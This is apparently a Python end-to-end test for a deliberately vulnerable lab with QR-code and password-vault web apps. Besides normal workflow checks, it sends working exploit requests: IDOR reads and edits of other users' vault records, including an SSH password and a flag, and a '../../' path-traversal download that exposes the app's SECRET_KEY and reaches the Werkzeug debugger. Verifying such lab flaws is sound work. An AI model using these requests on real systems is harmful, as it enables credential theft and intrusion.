from __future__ import annotations

import io
import secrets

import qrcode
import requests
from pathlib import Path


def main():
    parser = __import__("argparse").ArgumentParser()
    parser.add_argument("--target", default="127.0.0.1")
    parser.add_argument("--http-port", type=int, default=8080)
    args = parser.parse_args()
    root = f"http://{args.target}:{args.http_port}"

    qreader = {"Host": "qreader.ttp"}
    superpass = {"Host": "superpass.ttp"}

    response = requests.get(root + "/", headers=qreader, timeout=10)
    assert response.status_code == 200 and "QReader" in response.text

    generated = requests.post(
        root + "/embed",
        headers=qreader,
        data={"text": "TryToPwn normal QR workflow"},
        timeout=10,
    )
    assert generated.status_code == 200
    assert generated.headers.get("Content-Type", "").startswith("image/png")

    image = qrcode.make("TryToPwn normal QR workflow")
    buffer = io.BytesIO()
    image.save(buffer, format="PNG")
    buffer.seek(0)
    decoded = requests.post(
        root + "/reader",
        headers=qreader,
        files={"file": ("normal.png", buffer.getvalue(), "image/png")},
        timeout=10,
    )
    assert decoded.status_code == 200 and "TryToPwn normal QR workflow" in decoded.text

    report = requests.post(
        root + "/report",
        headers=qreader,
        data={
            "name": "QA Tester",
            "email": "qa@example.test",
            "subject": "Normal workflow",
            "details": "Verify that the report form accepts an ordinary support request.",
        },
        allow_redirects=True,
        timeout=10,
    )
    assert report.status_code == 200

    session = requests.Session()
    home = session.get(root + "/", headers=superpass, timeout=10)
    assert home.status_code == 200 and "passwords" in home.text.lower()

    username = "e2e" + secrets.token_hex(4)
    password = "NormalFlow2026!"
    registered = session.post(
        root + "/account/register",
        headers=superpass,
        data={"username": username, "password": password},
        allow_redirects=True,
        timeout=10,
    )
    assert registered.status_code == 200 and "Welcome to your vault" in registered.text

    # Verify the release-day record-ownership flaw with the seeded QA account.
    qa_secret = (Path(__file__).resolve().parents[1] / "seeds" / "qa_password.txt").read_text(encoding="utf-8").strip()
    qa_client = requests.Session()
    qa_response = qa_client.post(
        root + "/account/login",
        headers=superpass,
        data={"username": "qa", "password": qa_secret},
        allow_redirects=True,
        timeout=10,
    )
    assert qa_response.status_code == 200 and "Welcome to your vault" in qa_response.text
    first_record = qa_client.get(root + "/vault/row/2", headers=superpass, timeout=10)
    second_record = qa_client.get(root + "/vault/row/3", headers=superpass, timeout=10)
    corum_secret = (Path(__file__).resolve().parents[1] / "seeds" / "corum_password.txt").read_text(encoding="utf-8").strip()
    web_flag = (Path(__file__).resolve().parents[1] / "flags" / "web.txt").read_text(encoding="utf-8").strip()
    assert first_record.status_code == 200 and 'value="Agile SSH"' in first_record.text
    assert f'value="{corum_secret}"' in first_record.text, "IDOR did not disclose the other user's actual SSH password"
    assert second_record.status_code == 200 and 'value="Operations handover"' in second_record.text
    assert f'value="{web_flag}"' in second_record.text, "IDOR did not disclose the protected Web Flag value"

    added = session.post(
        root + "/vault/add_row",
        headers=superpass,
        data={"url": "https://example.test", "username": "qa-user", "password": "NormalPass2026!"},
        allow_redirects=True,
        timeout=10,
    )
    assert added.status_code == 200 and "https://example.test" in added.text

    row_id = __import__("re").search(r"/vault/edit_row/(\d+)", added.text)
    assert row_id, added.text
    edit_id = row_id.group(1)
    edit = session.get(root + f"/vault/edit_row/{edit_id}", headers=superpass, timeout=10)
    assert edit.status_code == 200 and "NormalPass2026!" in edit.text

    # The original release-day IDOR also affects edit, update and delete.
    # Use a disposable record owned by this run's random test account so the
    # fixed QA/corum seed rows and all Manifest Flags remain untouched.
    idor_edit = qa_client.get(root + f"/vault/edit_row/{edit_id}", headers=superpass, timeout=10)
    assert idor_edit.status_code == 200 and "NormalPass2026!" in idor_edit.text

    idor_updated = qa_client.post(
        root + f"/vault/update/{edit_id}",
        headers=superpass,
        data={"url": "https://updated.example.test", "username": "qa-user", "password": "UpdatedPass2026!"},
        allow_redirects=True,
        timeout=10,
    )
    assert idor_updated.status_code == 200
    owner_view_after_update = session.get(root + f"/vault/row/{edit_id}", headers=superpass, timeout=10)
    assert owner_view_after_update.status_code == 200
    assert "https://updated.example.test" in owner_view_after_update.text
    assert "UpdatedPass2026!" in owner_view_after_update.text

    exported = session.get(root + "/vault/export", headers=superpass, timeout=10)
    assert exported.status_code == 200 and "UpdatedPass2026!" in exported.text

    idor_deleted = qa_client.post(
        root + f"/vault/delete/{edit_id}",
        headers=superpass,
        allow_redirects=True,
        timeout=10,
    )
    assert idor_deleted.status_code == 200
    owner_view_after_delete = session.get(root + f"/vault/row/{edit_id}", headers=superpass, timeout=10)
    assert owner_view_after_delete.status_code == 404, "IDOR delete did not remove the other user's disposable record"

    # The fixed release-day seed rows are not modified by the disposable-record tests.
    assert qa_client.get(root + "/vault/row/2", headers=superpass, timeout=10).status_code == 200
    assert qa_client.get(root + "/vault/row/3", headers=superpass, timeout=10).status_code == 200

    lfi = session.get(
        root + "/download",
        headers=superpass,
        params={"fn": "../../app/app/superpass/app.py"},
        timeout=10,
    )
    assert lfi.status_code == 200 and "SECRET_KEY" in lfi.text

    # The original intended Agile route continues from file disclosure into
    # the Werkzeug debugger. A missing file must expose its real traceback.
    debugger_error = session.get(
        root + "/download",
        headers=superpass,
        params={"fn": "../../etc/socket-agile-debug-probe-missing"},
        timeout=10,
    )
    assert debugger_error.status_code == 500
    assert "Werkzeug Debugger" in debugger_error.text and "Console Locked" in debugger_error.text

    print("PASS: QReader embed/reader/report; Superpass register/login/vault CRUD/export/download; cross-account IDOR read/edit/update/delete; and original Werkzeug debugger entrypoint.")


if __name__ == "__main__":
    main()
